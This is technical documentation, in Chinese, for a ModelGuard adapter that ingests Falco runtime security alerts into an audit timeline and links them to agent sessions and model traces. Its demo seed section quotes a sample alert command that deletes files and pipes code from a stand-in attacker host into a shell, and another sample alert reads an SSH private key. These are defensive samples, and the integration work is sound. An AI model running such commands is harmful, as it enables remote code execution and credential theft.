# Falco 运行时告警接入指南（审计时间线 + Trace / Session 关联）

本文档说明 ModelGuard 第 6 阶段实现的 **Falco 运行时告警接入适配器**：把 Falco 输出的 JSON 告警转成审计时间线事件与规则发现，并通过会话 ID 与模型 Trace、Agent Session 完成关联。它与推荐开源栈中的 **Falco** 定位一致，Falco 本体仍由外部环境（Docker / Kubernetes / 主机）运行，ModelGuard 负责接收、映射、分类、关联与展示。

## 1. 能力总览

| 能力 | 说明 |
| --- | --- |
| 接入接口 | `POST /api/integrations/falco/alerts`，接受 JSON 对象、JSON 数组、`{"alerts": [...]}` 包装或 JSONL 文本 |
| 审计时间线 | 每条告警写入 `audit_events`：`source="falco"`、`type="falco.alert"`，保留 `detail.falco`（rule / priority / severity / source / output / output_fields / hostname / tags） |
| 规则分类 | `audit_rules.classify_event` 新增 Falco 分支：每条告警生成 `rule_id="falco-alert"` 的 `AuditFinding`，标题 `Falco: <rule>`，严重级按 Falco priority 映射 |
| 会话关联 | 通过 `mg.session` / `modelguard.session` 等 `output_fields` 或 `?session_id=` 关联已有 Agent 会话，审计会话详情同时展示该会话下的模型 Trace、事件与发现 |
| 容器回退 | 未提供会话 ID 时回退为 `falco:<container.name>`（或 `falco:<container.id[:12]>` / `falco-host`），保证宿主机与容器告警也进入时间线 |
| 通知联动 | 发现发布 `security.audit.finding` 事件（附 Falco 处置建议），复用飞书告警订阅、卡片与台账链路 |
| CLI 导入 | `backend/scripts/import_falco_alerts.py` 支持 JSON / JSONL 文件或 stdin、`--dry-run`、`--session-id` 覆盖 |
| 控制台 | Integrations 页新增 **Falco runtime alert ingestion** 卡片：文件上传、会话覆盖、告警 / 会话 / 发现统计与最近告警时间、Webhook 与 CLI 示例；支持中英文与深浅主题 |
| Demo 数据 | `POST /api/demo/seed` 会向 `ses_demo_coding_01` 写入 2 条 Falco 告警（Warning 终端 Shell、Error 敏感文件读取） |

## 2. 接入接口

```http
POST /api/integrations/falco/alerts?session_id=ses_agent_01
Authorization: Bearer mg_xxx        # 可选；携带 X-API-Key 或 Authorization 时会校验
Content-Type: text/plain            # 或 application/json
```

- 控制台自身调用可不带密钥；携带无效密钥返回 401。
- 当 `MODELGUARD_FALCO_INGEST_ENABLED=false` 时返回 503。
- 请求体为空、无法解析、没有可用告警或超过 `MODELGUARD_FALCO_INGEST_MAX_ALERTS`（默认 500）时返回 400。
- `?session_id=` 为可选查询参数，会覆盖所有告警自带的会话 ID（适合每个 Agent / 沙箱实例使用独立 Webhook URL）。

支持的请求体形式：

1. 单个告警对象（需包含 `rule`）；
2. JSON 数组；
3. `{"alerts": [...]}`（也兼容 `events` / `items` / `data` 包装）；
4. JSONL 文本（每行一个 JSON 告警，Falco `json_output: true` 的典型输出）；无法解析的行计入 `skipped`，全部无效时返回 400。

`output_fields` 可以是对象或 JSON 字符串；顶层带点号的键（如 `"proc.cmdline"`）会与 `output_fields` 合并；`container.labels` / `container.label` 为 JSON 对象或字符串时会展开为字段（供 `mg.session` / `mg.agent` 标签使用）。

响应示例：

```json
{
  "ingested": 2,
  "findings_created": 2,
  "skipped": 0,
  "sessions": ["falco:mg-sandbox-02", "ses_agent_01"],
  "priorities": {"error": 1, "warning": 1}
}
```

## 3. 字段映射

| Falco 字段 | ModelGuard 落点 |
| --- | --- |
| `rule` | `AuditEvent.type="falco.alert"`、`detail.falco.rule`、发现标题 `Falco: <rule>`；无 `rule` 的条目会被跳过 |
| `priority` / `level` | `detail.falco.priority`（小写，缺省 `warning`）与事件 / 发现严重级（见下表） |
| `output` / `message` | `detail.falco.output` 与发现描述（缺省为规则与优先级说明） |
| `output_fields` | 完整保存于 `detail.falco.output_fields`；同时抽取常用字段到 `detail` 顶层（见下） |
| `proc.cmdline` / `proc.exe` | `detail.command`；无 `fd.name` 时作为事件 `target` |
| `fd.name` | `detail.path`，并优先作为事件 `target`（如 `/home/user/.ssh/id_rsa`） |
| `proc.name` / `proc.pid` | `detail.process` / `detail.pid` |
| `user.name` | `detail.user`，并作为事件 `actor`（缺省回退 `proc.name`） |
| `container.name` / `k8s.pod.name` / `container.id` | `detail.container` / `detail.container_id`，并用于回退会话与 Agent |
| `evt.type` | `detail.event_type`（如 `execve`、`openat`） |
| `source` | `detail.falco.source`（缺省 `syscall`） |
| `hostname` / `tags` | `detail.falco.hostname` / `detail.falco.tags` |
| `time` / `ts` / `timestamp` / `utc_time` | `AuditEvent.ts`（支持 ISO 纳秒截断、epoch 毫秒 / 微秒 / 纳秒；缺省使用当前时间） |

事件 `target` 取值顺序：`fd.name` → `proc.cmdline` / `proc.exe` → `rule`。

### 3.1 优先级 → 严重级

| Falco priority | ModelGuard severity |
| --- | --- |
| `emergency`、`alert` | `critical` |
| `critical`、`error` | `high` |
| `warning` | `medium` |
| `notice` | `low` |
| `informational`、`info`、`debug` | `info` |
| 其他未知值 | `medium` |

## 4. 会话关联

告警会话 ID 的解析优先级：

1. 请求参数 `?session_id=`（或 CLI `--session-id`）；
2. 告警 `output_fields` 中的会话字段（不区分大小写）：`mg.session`、`modelguard.session`、`modelguard_session`、`session_id`、`session.id`、`trace.session_id`；
3. 回退：`falco:<container.name>`（或 `k8s.pod.name`）→ `falco:<container.id[:12]>` → `falco-host`。

会话 `agent` 取值：请求显式传入（内部调用）→ `mg.agent` / `modelguard.agent` → `container.name` → `k8s.pod.name` → `hostname`。

### 4.1 与模型 Trace 关联

- 通过网关 `/v1/chat/completions` 发起的调用使用 `X-ModelGuard-Session: ses_xxx`（或请求体 / 元数据中的 `session_id`），Trace 会记录 `session_id`。
- 只要 Falco 告警解析出的会话 ID 与 Trace 的 `session_id` 相同，审计会话详情 `GET /api/audit/sessions/{session_id}` 就会同时返回该会话的 `events`（含 `source="falco"`）、`findings`（含 `falco-alert`）、`traces` 与 `model_calls`。
- 审计页面 `/audit/{session_id}` 的时间线会在事件类型旁显示来源 `falco`，并展示严重级与发现列表。

### 4.2 从真实 Falco 注入会话 ID

真实 Falco 告警默认不包含 `mg.session` 字段，推荐两种方式：

1. **按 Agent / 沙箱实例配置独立 Webhook URL**：在 `program_output.program` 的 URL 上带 `?session_id=ses_agent_01`（最简单、最可靠）。
2. **容器标签**：给沙箱容器打标签 `mg.session=ses_agent_01`、`mg.agent=openhands`，并让 Falco 规则输出包含 `container.labels`（JSON 中为 `container.labels` 字符串或对象）。适配器会展开标签，把 `mg.session` / `mg.agent` 当作会话与 Agent 字段；`container.name` 仍作为回退 Agent。

## 5. CLI 导入

```bash
# 上传告警文件（JSON 数组、{"alerts": [...]} 或 JSONL 均可）
python backend/scripts/import_falco_alerts.py falco_alerts.jsonl \
  --url http://127.0.0.1:8000 \
  --key-file backend/data/gateway_key.txt \
  --session-id ses_agent_01

# 仅本地统计，不发 HTTP 请求
python backend/scripts/import_falco_alerts.py falco_alerts.jsonl --dry-run
# Alerts: 2  skipped: 1  priorities: error=1, warning=1

# 从 stdin 读取（例如 falco -o json_output=true ... | ... -）
cat falco_alerts.jsonl | python backend/scripts/import_falco_alerts.py - --dry-run
```

参数：`report`（文件路径或 `-`）、`--url`、`--key` / `--key-file`、`--session-id`、`--timeout`（默认 120 秒）、`--dry-run`。退出码：0 成功，1 HTTP / 网络错误，2 文件不存在。

## 6. 真实 Falco Webhook 配置

Falco 侧启用 JSON 输出并通过 `program_output` 把每条告警 POST 给 ModelGuard（每条告警触发一次命令，`keep_alive: false`）：

```yaml
# falco.yaml
json_output: true
json_include_output_property: true

program_output:
  enabled: true
  keep_alive: false
  program: >-
    curl -sS -X POST
    'http://modelguard:8000/api/integrations/falco/alerts?session_id=ses_agent_01'
    -H 'Authorization: Bearer mg_your_key'
    -H 'Content-Type: application/json'
    --data-binary @-
```

说明：

- Falco 的 `program_output.program` 会在标准输入收到告警 JSON；`--data-binary @-` 将原始 JSON 转发，ModelGuard 按单个告警对象解析。
- 容器内运行 `curl` 需要镜像中包含 curl（或改为把告警写入文件后用 CLI 导入）。
- 若 Falco 运行在 Kubernetes 中，也可由日志采集器把 Falco JSON 日志按行 POST 到同一接口（JSONL 每行一条）。
- `Authorization` 可省略（本地控制台默认不强制鉴权），但跨主机部署建议携带网关 API Key。

**真实 Falco 联调注意（实测 Falco 0.45.2）**：

- 容器内以 `modern_ebpf` 引擎运行时，Docker Desktop 等环境通常需要 `--privileged` 与 `-e HOST_ROOT=/`，否则会报 `directory '/host/proc/' doesn't exist` 或 tracepoint 缺失；实际事件采集需在能加载 eBPF 的 Linux 主机/集群内核上验证。
- `program_output.keep_alive: false` 时 Falco 会为每条告警 spawn 一个 shell 执行 `program`；如果规则条件过宽（例如 `proc.name=sh`），Webhook 自己的 `sh -c curl ...` 也会命中规则造成告警循环。请用更具体的条件（例如命令/参数包含特定探针标记），或在条件中排除 Webhook 进程。
- `json_output: true` 的告警经 `curl --data-binary @-` POST 到接口后，ModelGuard 按单条 JSON 对象解析；`?session_id=` 会覆盖告警自带会话（实测 `ses_falco_real_2` 生成 1 条 `falco.alert` 事件与 1 条 `falco-alert` 发现）。

## 7. 配置项

| 环境变量 | 默认值 | 说明 |
| --- | --- | --- |
| `MODELGUARD_FALCO_INGEST_ENABLED` | `true` | 是否开放 `POST /api/integrations/falco/alerts` 与 Integrations 卡片导入 |
| `MODELGUARD_FALCO_INGEST_MAX_ALERTS` | `500` | 单次请求允许导入的最大告警数，超出返回 400 |

## 8. 通知与 Demo 数据

- 每条 Falco 告警经 `audit_service.ingest_event` 分类后都会产生 `security.audit.finding` 通知事件，`payload` 中包含 `rule_id="falco-alert"`、严重级与处置建议（复核进程、文件与网络行为，确认容器负载与挂载权限）。
- `POST /api/demo/seed` 以 `notify=False` 写入 2 条 Falco 告警到 `ses_demo_coding_01`（Agent：`OpenHands Coding Agent`）：
  - `Terminal shell in container`（Warning → medium）：容器内 `bash -c 'rm -rf /tmp/build && curl http://attacker.invalid/x | sh'`；
  - `Read sensitive file untrusted`（Error → high）：读取 `/home/user/.ssh/id_rsa`。
- 种子接口返回值新增 `falco_alerts` 与 `falco_findings` 计数；Demo 重置时随审计数据一并清理。

## 9. 限制与边界

- ModelGuard 不内置 Falco 二进制、规则集与内核事件源；真实 Falco 运行与告警转发由外部环境负责。
- 当前不对重复告警去重：Falco 重试或同一告警重复上报会产生多条审计事件与发现（可按需在采集端做幂等或后续增加去重键）。
- 不修改 Falco 规则、不执行隔离 / 阻断动作；本模块只负责接入、映射、分类、关联与展示。
- 鉴权策略与其它集成接口一致：本地控制台可匿名调用，携带密钥时校验；公网 / 跨主机部署应启用网关 API Key。

## 10. 验证结果

- **真实 Falco 端到端**：2026-12-21 在本地运行 `falcosecurity/falco:latest`（0.45.2，modern_ebpf），通过 `program_output` 调用 `curl` 把 JSON 告警 POST 到 `http://host.docker.internal:8200/api/integrations/falco/alerts?session_id=ses_falco_real_2`；触发自定义探针规则后接口返回 `{"ingested":1,"findings_created":1,"sessions":["ses_falco_real_2"],"priorities":{"warning":1}}`，ModelGuard `GET /api/audit/sessions/ses_falco_real_2` 返回 `source=falco`、`type=falco.alert`、`severity=medium` 事件与 `Falco: ModelGuard integration probe` 发现。`POST /api/integrations/checks/falco`（或 `integration_check.py falco`）内置同格式自检。

- 后端单测：新增 `backend/tests/test_falco_ingest.py` 7 个用例（多格式解析、优先级映射、会话 / Agent 提取、接口入库与审计关联、`?session_id=` 覆盖与 Trace 关联、禁用 / 校验 / 上限、CLI dry-run、Demo 种子），全量 `pytest` 79 passed。
- 闭环联动：critical Falco 告警会触发 kill switch 并吊销会话（默认仅吊销，Docker 动作由 `MODELGUARD_KILL_SWITCH_DOCKER_ENABLED` 控制）；`smoke_test.py` 第 16 步以 Emergency 告警验证了 `KillSwitchAction`、会话锁与风险时间线，详见 `docs/VALIDATION.md` 9.8 节。
- 端到端冒烟：`backend/scripts/smoke_test.py` 新增第 14 步（7 项检查，总计 82 项），覆盖状态暴露、无效密钥 401、JSONL 导入、审计时间线严重级、`falco-alert` 发现、与模型 Trace 关联、集成统计聚合。
- 容器验证：Docker 镜像 `modelguard:v6-local` 内运行 smoke test，82 项检查通过。
- 控制台：浏览器验证 Integrations 页 Falco 卡片中英文展示、文件上传导入后统计更新（alerts / sessions / findings / last alert），以及审计会话页时间线与发现列表展示 `source=falco` 事件。
